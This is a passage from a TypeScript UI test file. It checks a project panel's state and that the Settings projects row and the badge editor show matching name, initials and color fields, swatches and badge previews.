    await FLUSH();
    await FLUSH();
    expect(calls.openProject).toEqual([2]);
    expect(counts()).toMatch(/^\d+ Running · \d+ Total$/);
    expect(pane.textContent).not.toContain("Not checked while closed");
    expect(open.style.display).toBe("none");
    panelDispose(app);
    root.remove();
  });

  it("the Settings ▸ Projects row and the badge editor show the same fields", async () => {
    const { root, app } = await multiProject();
    app.openEditPane(1);
    const fieldsOf = (el: ParentNode): string[] =>
      [...el.querySelectorAll<HTMLElement>("[data-field]")]
        .map((f) => f.dataset.field!)
        .filter((f) => f === "name" || f === "initials" || f === "color");
    const swatchesOf = (el: ParentNode): string[] =>
      [...el.querySelectorAll<HTMLElement>('[data-field="color"] [data-color]')].map((s) => s.dataset.color!);
    const pane = app.editPaneElement!;
    app.openSettings("projects");
    const row = app.settingsPaneElement!.querySelector<HTMLElement>('.chappa-projects-row[data-project-id="1"]')!;
    expect(fieldsOf(pane)).toEqual(["name", "initials", "color"]);
    expect(fieldsOf(row)).toEqual(fieldsOf(pane));
    expect(swatchesOf(row)).toEqual(swatchesOf(pane));
    expect(row.querySelector<HTMLInputElement>('[data-field="initials"]')!.maxLength).toBe(
      pane.querySelector<HTMLInputElement>('[data-field="initials"]')!.maxLength,
    );
    expect(row.querySelector("[data-role='badge-preview']")).not.toBeNull();
    expect(pane.querySelector("[data-role='badge-preview']")).not.toBeNull();
    panelDispose(app);
    root.remove();
  });
});
